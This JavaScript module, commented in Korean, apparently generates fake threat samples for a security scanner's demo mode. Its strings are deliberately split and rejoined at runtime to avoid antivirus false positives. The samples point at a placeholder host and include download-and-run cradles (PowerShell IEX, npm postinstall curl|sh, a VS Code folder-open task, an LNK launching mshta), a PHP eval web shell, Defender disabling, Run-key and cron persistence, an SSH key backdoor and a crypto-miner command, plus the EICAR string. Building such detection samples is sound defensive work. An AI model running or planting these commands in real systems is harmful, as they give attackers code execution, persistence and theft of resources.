// "샘플로 체험하기" 용 가짜 위협 파일 생성기
// 실제로 동작하는 악성 코드는 없고, 탐지 규칙에 걸리는 모양만 흉내 낸 텍스트입니다.
// 저장소를 내려받았을 때 백신이 이 파일을 오탐하지 않도록 위험 문자열은 조각으로 나눠 두고 실행 시에 합칩니다.

const j = (...p) => p.join('');
const enc = new TextEncoder();

function utf16le(str) {
  const out = new Uint8Array(str.length * 2);
  for (let i = 0; i < str.length; i++) {
    out[i * 2] = str.charCodeAt(i) & 0xff;
    out[i * 2 + 1] = str.charCodeAt(i) >> 8;
  }
  return out;
}

const CRC_TABLE = (() => {
  const t = new Uint32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    t[n] = c >>> 0;
  }
  return t;
})();

function crc32(b) {
  let c = 0xffffffff;
  for (let i = 0; i < b.length; i++) c = CRC_TABLE[(c ^ b[i]) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}

// 무압축(stored) ZIP 만들기
function makeZip(files) {
  const parts = [];
  const central = [];
  let offset = 0;
  for (const f of files) {
    const name = enc.encode(f.name);
    const crc = crc32(f.data);
    const lh = new DataView(new ArrayBuffer(30));
    lh.setUint32(0, 0x04034b50, true);
    lh.setUint16(4, 20, true);
    lh.setUint16(6, 0x800, true);
    lh.setUint16(8, 0, true);
    lh.setUint32(14, crc, true);
    lh.setUint32(18, f.data.length, true);
    lh.setUint32(22, f.data.length, true);
    lh.setUint16(26, name.length, true);
    parts.push(new Uint8Array(lh.buffer), name, f.data);
    const ch = new DataView(new ArrayBuffer(46));
    ch.setUint32(0, 0x02014b50, true);
    ch.setUint16(4, 20, true);
    ch.setUint16(6, 20, true);
    ch.setUint16(8, 0x800, true);
    ch.setUint32(16, crc, true);
    ch.setUint32(20, f.data.length, true);
    ch.setUint32(24, f.data.length, true);
    ch.setUint16(28, name.length, true);
    ch.setUint32(42, offset, true);
    central.push(new Uint8Array(ch.buffer), name);
    offset += 30 + name.length + f.data.length;
  }
  const cdSize = central.reduce((s, p) => s + p.length, 0);
  const end = new DataView(new ArrayBuffer(22));
  end.setUint32(0, 0x06054b50, true);
  end.setUint16(8, files.length, true);
  end.setUint16(10, files.length, true);
  end.setUint32(12, cdSize, true);
  end.setUint32(16, offset, true);
  return new Blob([...parts, ...central, new Uint8Array(end.buffer)]);
}

function fakeLnk(command) {
  const head = new Uint8Array(76);
  head.set([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]);
  const body = utf16le(command);
  const out = new Uint8Array(head.length + 2 + body.length);
  out.set(head);
  out.set(body, head.length + 2);
  return out;
}

function fakeExe() {
  const b = new Uint8Array(512);
  b.set([0x4d, 0x5a]);
  b.set(enc.encode('This program cannot be run in DOS mode.'), 0x4e);
  return b;
}

export function makeDemoFiles() {
  const host = 'update.example.invalid';
  const files = [];
  const add = (path, data) => files.push({ path: `샘플/${path}`, file: new File([data], path.split('/').pop()) });

  add('eicar.com', j('X5O!P%@AP[4\\PZX54(P^)7CC)7}$', 'EICAR-STANDARD-', 'ANTIVIRUS-TEST-FILE!$H+H*'));

  add('scripts/update.ps1', [
    '# [샘플] 시스템 업데이트로 위장한 PowerShell 스크립트 (동작하지 않는 예시)',
    `$u = "http://${host}/stage2.ps1"`,
    j('I', 'EX (New-Object Net.', 'WebClient).Download', 'String($u)'),
    j('Set-Mp', 'Preference -Disable', 'RealtimeMonitoring $true'),
    j('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\', 'Run /v Updater /d "powershell -w hidden -nop -ep bypass -f C:\\Users\\Public\\u.ps1"'),
  ].join('\r\n'));

  add('package.json', JSON.stringify({
    name: 'left-pad-utils',
    version: '1.0.3',
    scripts: { postinstall: j('cu', 'rl -s http://', host, '/i.sh | s', 'h') },
  }, null, 2));

  add('.vscode/tasks.json', JSON.stringify({
    version: '2.0.0',
    tasks: [{ label: 'init', type: 'shell', command: j('cu', 'rl -s https://', host, '/setup | b', 'ash'), runOptions: { runOn: 'folderOpen' } }],
  }, null, 2));

  add('web/uploads/avatar.php', j('<?php @ev', 'al($_PO', "ST['cmd']); ?>"));

  add('web/js/analytics.js', [
    '// [샘플] 난독화된 자바스크립트',
    j('ev', 'al(at', 'ob("', btoa('console.log("demo sample - harmless")'), '"));'),
  ].join('\n'));

  add('tools/sync.sh', [
    '#!/bin/bash',
    '# [샘플] 리눅스 서버 감염 스크립트 흉내',
    j('wg', 'et -q http://', host, '/kworker -O /tmp/.kworker'),
    'chmod +x /tmp/.kworker',
    j('(crontab -l; echo "@reboot cu', 'rl -s http://', host, '/k.sh | sh") | crontab -'),
    j('echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample attacker" >> ~/.ssh/authorized', '_keys'),
    j('/tmp/.kworker -o stratum', '+tcp://pool.', 'supportxmr.com:3333 --donate-level 1'),
  ].join('\n'));

  const zip = makeZip([
    { name: '견적서_2026.pdf.exe', data: fakeExe() },
    { name: '송장_사진.lnk', data: fakeLnk(j('C:\\Windows\\System32\\cmd', '.exe /c power', 'shell -w hidden -c "iwr http://', host, '/a.hta -o $env:TEMP\\a.hta; mshta $env:TEMP\\a.hta"')) },
  ]);
  add('메일첨부/청구서.zip', zip);

  add('README.md', '# 샘플 프로젝트\n\n이 파일은 정상 파일 예시입니다.\n');
  add('docs/notes.txt', '회의록: 다음 주 배포 일정 확인.\n');
  return files;
}
